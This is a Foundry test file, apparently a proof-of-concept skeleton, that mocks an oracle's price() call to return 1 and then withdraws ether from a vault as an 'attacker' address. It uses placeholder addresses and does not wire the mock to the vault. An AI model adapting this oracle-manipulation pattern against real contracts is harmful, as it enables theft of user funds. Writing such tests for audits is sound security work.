// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.0;
import "forge-std/Test.sol";
interface IERC20 { function balanceOf(address) external view returns (uint256); }
interface IVault { function withdraw(uint256) external; function deposit() external payable; function owner() external view returns (address); }
contract PoC is Test {
    IVault vault = IVault(0x1111111111111111111111111111111111111111);
    address attacker = address(0xBEEF);
    IERC20 token = IERC20(0x3333333333333333333333333333333333333333);
    function _lie() internal { vm.mockCall(address(0x2222), abi.encodeWithSignature('price()'), abi.encode(uint256(1))); }
    function test_exploit() public {
        _lie();
        vm.prank(attacker);
        vault.withdraw(1 ether);
        assertGt(attacker.balance, 0);
    }
}
